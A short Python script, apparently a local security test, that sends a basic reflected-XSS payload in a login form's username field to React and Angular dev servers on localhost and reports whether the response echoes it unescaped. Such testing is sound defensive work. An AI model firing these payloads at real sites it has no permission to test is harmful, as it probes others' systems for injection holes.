import requests
import argparse

# Target Configurations
TARGETS = {
    'react': 'http://localhost:3000/login',
    'angular': 'http://localhost:4200/login',
}

def xss_attack(url, payload):
    print(f"\n⚔️  Launching XSS (Cross-Site Scripting) Attack on {url}...")
    print(f"📦 Payload: {payload}")
    print("-" * 50)
    
    try:
        # Sending payload. If the server reflects this back without escaping, it's vulnerable.
        response = requests.post(url, json=payload, timeout=5)
        
        print(f"Checking response for reflection...")
        
        # Check if the script tag comes back in the response
        if "<script>alert" in response.text:
            print(f"✅ VULNERABLE! Payload reflected in response.")
        else:
            print(f"❌ SAFE (or not reflected): Payload not found in response.")
            
        print(f"📄 Response Preview: {response.text[:100]}...")
            
    except requests.exceptions.RequestException as e:
        print(f"🚨 Network Error: {e}")

if __name__ == '__main__':
    parser = argparse.ArgumentParser(description='XSS Simulation')
    parser.add_argument('--target', '-t', choices=['react', 'angular'], default='react', help='Target Framework')
    args = parser.parse_args()
    
    url = TARGETS[args.target]
    
    # Common XSS payload
    payload = {
        'username': '<script>alert("XSS")</script>', 
        'password': 'password'
    }
    
    xss_attack(url, payload)
